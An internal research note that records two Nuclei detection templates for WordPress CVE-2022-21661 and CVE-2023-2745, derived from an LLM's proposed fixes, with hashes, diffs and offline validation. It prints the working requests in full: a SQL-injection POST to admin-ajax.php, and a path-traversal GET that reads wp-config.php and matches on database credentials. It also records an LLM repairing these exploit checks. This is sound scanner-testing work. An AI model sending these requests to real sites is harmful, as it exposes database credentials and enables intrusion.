# NOTE — D-115 B3-lite: two derived templates from the LLM's proposed fixes (2026-11-27)

**Status: files only. Offline. No lab, no target contact, no payload execution, no
benchmark, no commit.** The stock templates, mapping, catalog, evidence contracts and
runtime are unchanged. The two new files are **not** wired into the catalog/contract
and are not used by any runtime path; they exist for a future lab control-pair run.

Source of the fixes: `d115-capability-2026-11-27/results.json` +
`prompts/CVE-2022-21661.json` / `prompts/CVE-2023-2745.json` (the `deepseek-flash`
answers from D-115 B1). The templates implement **only** the LLM's proposed
request/flow fix; nothing was added or “improved”.

---

## 1. Files and sha256

| file | sha256 | id / derived_of | stock (unchanged) |
|---|---|---|---|
| `experiments/methods/nuclei/templates/derived/CVE-2022-21661-fix.yaml` | **`34c3dd2c22fadf4448c6c472c3cb164e197467404abc446b618316d77ff73592`** | `CVE-2022-21661` | `CVE-2022-21661.yaml` `df0a1983452a0d83…` |
| `experiments/methods/nuclei/templates/derived/CVE-2023-2745-fix.yaml` | **`6a8164c611db132c23c3c7494454b75d7327b4c05834f502a700c08d9c7cd5ba`** | `CVE-2023-2745` | `CVE-2023-2745.yaml` `148321b8f61b31d4…` |

Both keep the stock template `id` (the pinned-stock gate binds an artifact to its CVE);
the derived file is distinguished by its path + sha + `metadata.derived_of`.

---

## 2. Final request shape (for the lab control-pair run)

### 2.1 CVE-2022-21661-fix

```
POST {{BaseURL}}/wp-admin/admin-ajax.php
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

action=ecsload&query={"tax_query":{"0":{"field":"term_taxonomy_id","terms":["1"]}}}&ecs_ajax_settings={"post_id":"1", "current_page":1, "widget_id":1, "theme_id":1, "max_num_pages":10}
```

Body bytes: **185**; body sha256 in the gate record:
`90d22dc2c6aebe139f7dde4a8fc8560744514ebcb8e0cc402836cc14bdf2b3b3`. One POST,
no auth, no redirect follow. Matcher (stock DSL, unchanged):

```
status_code == 200
contains(content_type, "text/html")
contains(body, "WordPress database error:")
contains(body, "error in your SQL syntax")
condition: and
```

### 2.2 CVE-2023-2745-fix

```
GET {{BaseURL}}/wp-login.php?wp_lang=../../../../../../../wp-config.php
Host: {{Hostname}}
```

No body, no auth, no redirect follow, one request, **no flow / no prerequisite block**.
Matcher (stock block-2 DSL, unchanged):

```
contains_all(body, "DB_NAME", "DB_PASSWORD")
status_code == 200
condition: and
```

---

## 3. Diff vs stock — proof that only the LLM fix changed

### 3.1 CVE-2022-21661 (stock → fix)

**Functional diff inside `http:` — exactly one value:**

```
- action=ecsload&query={... "terms":[""] ...}&ecs_ajax_settings=...
+ action=ecsload&query={... "terms":["1"] ...}&ecs_ajax_settings=...
```

Everything else in the request/matcher is the stock artifact verbatim: the same
`raw` POST, the same `Host`/`Content-Type` headers, the same body apart from the one
term value, and the same DSL matcher (status 200 + content_type + the two SQL-error
words). The LLM's answer named exactly those two words + status 200; retaining the
stock DSL's `content_type` condition keeps the diff minimal and does not add a new
check.

Non-functional (documentation/integrity only): derived header comment, `info.name`/
`author`/`description`, `metadata.derived_of`/`fix_source`, tags, and removal of the
stock `# digest:` line (the stock signature no longer matches these bytes; keeping it
would be misleading). **No endpoint, header, body value other than `terms`, matcher,
auth, payload or request count changed.**

### 3.2 CVE-2023-2745 (stock → fix)

**Functional diff:**

```
- flow: http(1) && http(2)
- block 1: GET /  + internal matcher contains(body, "/wp-content/plugins")
+ block 2 is dispatched directly (the only http block)
  block 2 request: GET /wp-login.php?wp_lang=../../../../../../../wp-config.php  (identical)
  matcher: contains_all(body, "DB_NAME", "DB_PASSWORD") + status 200              (identical)
- metadata.max-request: 2
+ metadata.max-request: 1
```

The block-2 request and its matcher are byte-identical to the stock lines (the diff
shows them as context, not `-`/`+`). **No payload, endpoint, header, auth or new
request was added; the only functional change is removing the flow gate and the
prerequisite block that prevented block 2 from running.**

Non-functional: derived header comment, `info.name`/`author`/`description`,
`metadata.derived_of`/`fix_source`, tags, `max-request` (2→1, reflecting the removed
block), and removal of the stock `# digest:` line.

---

## 4. Verification performed (no target execution)

1. **YAML parse** with the project loader `runtime.yaml_safe` — both parse.
2. **Pinned-stock artifact gate** (`runtime.nuclei_matchers.validate_pinned_stock_artifact`,
   `cve_id=<id>`, no execution): both `ok: true`; 1 block / 1 request each.
   - 21661: `POST /wp-admin/admin-ajax.php`, 185 body bytes, headers
     `Host`/`Content-Type`, no credential header, no traversal/exec allowance.
   - 2745: `GET /wp-login.php?wp_lang=…/wp-config.php`, no body, no credential
     header; `traversal_allowance: false` at the gate (see §5).
3. **Nuclei grammar validation** with the local pinned-family binary
   `/home/walkzz/go/bin/nuclei` (v3.11.0):
   `nuclei -validate -t <file> -duc -nc -ni -nh` →
   **“All templates validated successfully”** for both.
   The campaign's pinned binary is v3.11.1 (`c4958814…`); the local validator is
   v3.11.0, a grammar-compatible version. No target/URL was supplied; `-validate`
   does not send requests.
4. Stock files re-hashed after the work: `CVE-2022-21661.yaml`
   `df0a1983452a0d83…`, `CVE-2023-2745.yaml` `148321b8f61b31d4…` — unchanged.

---

## 5. Lab run / admission notes (not done here)

- **Direct lab run** (the intended next step) can use the two files verbatim:
  `nuclei -u <loopback-case> -t <derived-file> -j -nc -duc -ni -nh -timeout 10 -sresp -srd <out>/rr -o <out>/nuclei.jsonl`
  (no redirect follow; loopback only). Expected control pair: affected target → the
  template's words match at the stated status; fixed control → no match. This note
  does **not** run it.
- **If these files are later admitted to Fusion v2** (not done here), the 2745 request
  contains a `wp_lang=../../…` traversal parameter. The runtime request policy may
  block it unless a **sha-scoped traversal allowance** is added (the same mechanism
  as CVE-2021-41773, D-093 §D5) — that is a separate decision/change, not part of
  B3-lite. A direct nuclei lab run is unaffected.
- **21661** is a normal POST (no traversal/credential); the only requirement is the
  target's WP_Query path actually rendering the DB error with `terms:["1"]`, which the
  control pair is meant to measure.

---

## 6. What changed / did not change

- **Added**: the two derived templates above and this NOTE.
- **Not changed**: stock `CVE-2022-21661.yaml` / `CVE-2023-2745.yaml`, mapping,
  catalog, evidence contracts, runtime, scorer, GT, cohort, freeze manifest. No
  catalog/contract entry was added for the new files; they are inert until a later
  decision. No lab/benchmark/payload execution; no commit.
